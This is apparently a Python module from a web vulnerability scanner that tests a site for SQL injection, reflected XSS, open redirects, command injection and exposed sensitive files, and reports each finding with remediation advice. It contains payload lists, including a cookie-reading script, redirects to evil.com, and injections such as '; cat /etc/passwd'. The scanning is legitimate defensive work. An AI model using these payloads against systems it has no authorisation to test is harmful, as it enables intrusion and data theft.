import threading
from core import (Finding, HTTPClient, ScanConfig,
                  extract_forms, extract_params,
                  print_status, get_base_url)
from urllib.parse import urljoin, urlparse, urlencode

# ─── SQL Injection ────────────────────────────────────────

SQL_PAYLOADS = [
    "'",
    "''",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR 1=1 --",
    "' OR 1=1#",
    "' OR 1=1/*",
    "') OR ('1'='1",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "1 AND 1=1",
    "1 AND 1=2",
    "' AND SLEEP(2)--",
    "'; WAITFOR DELAY '0:0:2'--",
]

SQL_ERRORS = [
    "sql syntax",
    "mysql_fetch",
    "ora-01756",
    "sqlite_error",
    "pg_query",
    "syntax error",
    "unclosed quotation",
    "quoted string not properly terminated",
    "microsoft ole db",
    "odbc sql server driver",
    "warning: mysql",
    "valid mysql result",
    "you have an error in your sql",
    "division by zero",
    "supplied argument is not a valid mysql",
    "error in your sql syntax",
    "postgresql error",
    "sqlite3.operationalerror",
]

def test_sqli_url(url, client):
    findings = []
    params = extract_params(url)

    if not params:
        return findings

    parsed = urlparse(url)
    base = parsed.scheme + "://" + parsed.netloc + parsed.path

    for param, value in params.items():
        for payload in SQL_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            response = client.get(base, params=test_params)
            if not response:
                continue

            body = response.text.lower()
            for error in SQL_ERRORS:
                if error in body:
                    findings.append(Finding(
                        title="SQL Injection — " + param,
                        severity=Finding.CRITICAL,
                        description="Parameter '" + param +
                                    "' vulnerable to SQL injection.",
                        evidence="Payload: " + payload +
                                 "\nError: " + error,
                        url=url,
                        remediation="Use prepared statements and parameterized queries.",
                        vuln_type="SQL Injection"
                    ))
                    return findings

    return findings

def test_sqli_forms(forms, client):
    findings = []
    for form in forms:
        action = form["action"]
        method = form["method"]

        for inp in form["inputs"]:
            if not inp["name"]:
                continue
            if inp["type"] in ["submit", "button", "hidden"]:
                continue

            for payload in SQL_PAYLOADS[:8]:
                form_data = {}
                for i in form["inputs"]:
                    form_data[i["name"]] = i["value"]
                form_data[inp["name"]] = payload

                if method == "post":
                    response = client.post(action, data=form_data)
                else:
                    response = client.get(action, params=form_data)

                if not response:
                    continue

                body = response.text.lower()
                for error in SQL_ERRORS:
                    if error in body:
                        findings.append(Finding(
                            title="SQL Injection in Form — " + inp["name"],
                            severity=Finding.CRITICAL,
                            description="Form field '" + inp["name"] +
                                        "' vulnerable to SQL injection.",
                            evidence="Form: " + action +
                                     "\nField: " + inp["name"] +
                                     "\nPayload: " + payload,
                            url=action,
                            remediation="Use prepared statements. Never concatenate user input into SQL.",
                            vuln_type="SQL Injection"
                        ))
                        return findings
    return findings

# ─── XSS Testing ──────────────────────────────────────────

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "<body onload=alert('XSS')>",
    "'><script>alert('XSS')</script>",
    "\"><script>alert('XSS')</script>",
    "<script>alert(document.cookie)</script>",
    "<img src=\"x\" onerror=\"alert('XSS')\">",
    "<<SCRIPT>alert('XSS')//<</SCRIPT>",
    "<ScRiPt>alert('XSS')</ScRiPt>",
    "%3Cscript%3Ealert('XSS')%3C/script%3E",
]

def test_xss_url(url, client):
    findings = []
    params = extract_params(url)

    if not params:
        return findings

    parsed = urlparse(url)
    base = parsed.scheme + "://" + parsed.netloc + parsed.path

    for param, value in params.items():
        for payload in XSS_PAYLOADS[:6]:
            test_params = params.copy()
            test_params[param] = payload

            response = client.get(base, params=test_params)
            if not response:
                continue

            if payload.lower() in response.text.lower():
                findings.append(Finding(
                    title="Reflected XSS — " + param,
                    severity=Finding.HIGH,
                    description="Parameter '" + param +
                                "' reflects unsanitized input.",
                    evidence="Payload reflected: " + payload,
                    url=url,
                    remediation="Encode all output. Use Content-Security-Policy.",
                    vuln_type="XSS"
                ))
                break

    return findings

def test_xss_forms(forms, client):
    findings = []
    for form in forms:
        action = form["action"]
        method = form["method"]

        for inp in form["inputs"]:
            if not inp["name"]:
                continue
            if inp["type"] in ["submit", "button", "hidden"]:
                continue

            for payload in XSS_PAYLOADS[:4]:
                form_data = {}
                for i in form["inputs"]:
                    form_data[i["name"]] = i["value"]
                form_data[inp["name"]] = payload

                if method == "post":
                    response = client.post(action, data=form_data)
                else:
                    response = client.get(action, params=form_data)

                if not response:
                    continue

                if payload.lower() in response.text.lower():
                    findings.append(Finding(
                        title="XSS in Form — " + inp["name"],
                        severity=Finding.HIGH,
                        description="Form field reflects unsanitized input.",
                        evidence="Form: " + action +
                                 "\nField: " + inp["name"] +
                                 "\nPayload reflected in response.",
                        url=action,
                        remediation="Sanitize and encode all user input before output.",
                        vuln_type="XSS"
                    ))
                    break

    return findings

# ─── Open Redirect ────────────────────────────────────────

REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "https://evil.com/fake-login",
    "\\\\evil.com",
    "https:evil.com",
    "/\\evil.com",
]

REDIRECT_PARAMS = [
    "url", "redirect", "next", "return",
    "returnurl", "return_url", "redirect_url",
    "goto", "target", "link", "dest", "destination"
]

def test_open_redirect(url, client):
    findings = []
    params = extract_params(url)

    for param in params:
        if param.lower() in REDIRECT_PARAMS:
            for payload in REDIRECT_PAYLOADS:
                parsed = urlparse(url)
                base = parsed.scheme + "://" + parsed.netloc + parsed.path
                test_params = params.copy()
                test_params[param] = payload

                response = client.get(base, params=test_params)
                if not response:
                    continue

                if response.url and "evil.com" in response.url:
                    findings.append(Finding(
                        title="Open Redirect — " + param,
                        severity=Finding.MEDIUM,
                        description="Parameter '" + param +
                                    "' redirects to external sites.",
                        evidence="Redirected to: " + response.url,
                        url=url,
                        remediation="Validate redirect URLs against whitelist.",
                        vuln_type="Open Redirect"
                    ))
                    break

    return findings

# ─── Sensitive Files ──────────────────────────────────────

SENSITIVE_PATHS = [
    "/.git/HEAD",
    "/.git/config",
    "/.env",
    "/config.php",
    "/wp-config.php",
    "/configuration.php",
    "/config.yml",
    "/config.yaml",
    "/database.yml",
    "/settings.py",
    "/local_settings.py",
    "/.htaccess",
    "/web.config",
    "/phpinfo.php",
    "/info.php",
    "/test.php",
    "/admin",
    "/admin.php",
    "/administrator",
    "/phpmyadmin",
    "/backup",
    "/backup.zip",
    "/backup.sql",
    "/dump.sql",
    "/db.sql",
    "/robots.txt",
    "/sitemap.xml",
    "/.DS_Store",
    "/crossdomain.xml",
    "/clientaccesspolicy.xml",
]

def test_sensitive_files(base_url, client):
    findings = []
    print_status("Testing " + str(len(SENSITIVE_PATHS)) +
                 " sensitive paths...", "info")

    for path in SENSITIVE_PATHS:
        url = base_url.rstrip("/") + path
        response = client.get(url)

        if not response:
            continue

        if response.status_code == 200:
            severity = Finding.HIGH
            if path in ["/robots.txt", "/sitemap.xml"]:
                severity = Finding.INFO
            elif path in ["/.git/HEAD", "/.env",
                          "/wp-config.php", "/config.php"]:
                severity = Finding.CRITICAL

            findings.append(Finding(
                title="Sensitive File Exposed: " + path,
                severity=severity,
                description="Sensitive file accessible without authentication.",
                evidence="HTTP 200: " + url,
                url=url,
                remediation="Restrict access to sensitive files. Remove from web root.",
                vuln_type="Sensitive File Exposure"
            ))
            print_status("Found: " + path +
                         " (" + str(response.status_code) + ")", "warning")

        elif response.status_code == 403:
            findings.append(Finding(
                title="Forbidden Resource: " + path,
                severity=Finding.LOW,
                description="Resource exists but access denied.",
                evidence="HTTP 403: " + url,
                url=url,
                remediation="Verify this resource should exist on the server.",
                vuln_type="Sensitive File Exposure"
            ))

    return findings

# ─── Command Injection ────────────────────────────────────

CMD_PAYLOADS = [
    "; ls",
    "| ls",
    "&& ls",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "; whoami",
    "| whoami",
    "`whoami`",
    "$(whoami)",
    "; dir",
    "| dir",
    "&& dir",
]

CMD_ERRORS = [
    "root:x:0:0",
    "bin/bash",
    "bin/sh",
    "volume serial number",
    "directory of c:\\",
    "www-data",
    "daemon",
]

def test_cmd_injection(url, client):
    findings = []
    params = extract_params(url)

    if not params:
        return findings

    parsed = urlparse(url)
    base = parsed.scheme + "://" + parsed.netloc + parsed.path

    for param, value in params.items():
        for payload in CMD_PAYLOADS[:6]:
            test_params = params.copy()
            test_params[param] = value + payload

            response = client.get(base, params=test_params)
            if not response:
                continue

            body = response.text.lower()
            for error in CMD_ERRORS:
                if error in body:
                    findings.append(Finding(
                        title="Command Injection — " + param,
                        severity=Finding.CRITICAL,
                        description="Parameter '" + param +
                                    "' vulnerable to command injection.",
                        evidence="Payload: " + payload +
                                 "\nResponse contained: " + error,
                        url=url,
                        remediation="Never pass user input to system commands.",
                        vuln_type="Command Injection"
                    ))
                    return findings

    return findings

# ─── Run All Tests ────────────────────────────────────────

def run_vuln_tests(url, client, html, forms):
    all_findings = []
    base_url = get_base_url(url)

    print_status("Testing SQL Injection...", "info")
    all_findings.extend(test_sqli_url(url, client))
    all_findings.extend(test_sqli_forms(forms, client))
    sqli_count = len([f for f in all_findings
                      if f.vuln_type == "SQL Injection"])
    if sqli_count:
        print_status("SQLi findings: " + str(sqli_count), "warning")
    else:
        print_status("No SQL injection found.", "success")

    print_status("Testing XSS...", "info")
    xss_before = len(all_findings)
    all_findings.extend(test_xss_url(url, client))
    all_findings.extend(test_xss_forms(forms, client))
    xss_count = len(all_findings) - xss_before
    if xss_count:
        print_status("XSS findings: " + str(xss_count), "warning")
    else:
        print_status("No XSS found.", "success")

    print_status("Testing open redirects...", "info")
    redirect_findings = test_open_redirect(url, client)
    all_findings.extend(redirect_findings)
    if redirect_findings:
        print_status("Redirect issues: " +
                     str(len(redirect_findings)), "warning")
    else:
        print_status("No open redirects found.", "success")

    print_status("Testing command injection...", "info")
    cmd_findings = test_cmd_injection(url, client)
    all_findings.extend(cmd_findings)
    if cmd_findings:
        print_status("Command injection findings: " +
                     str(len(cmd_findings)), "warning")
    else:
        print_status("No command injection found.", "success")

    print_status("Testing sensitive file exposure...", "info")
    file_findings = test_sensitive_files(base_url, client)
    all_findings.extend(file_findings)

    return all_findings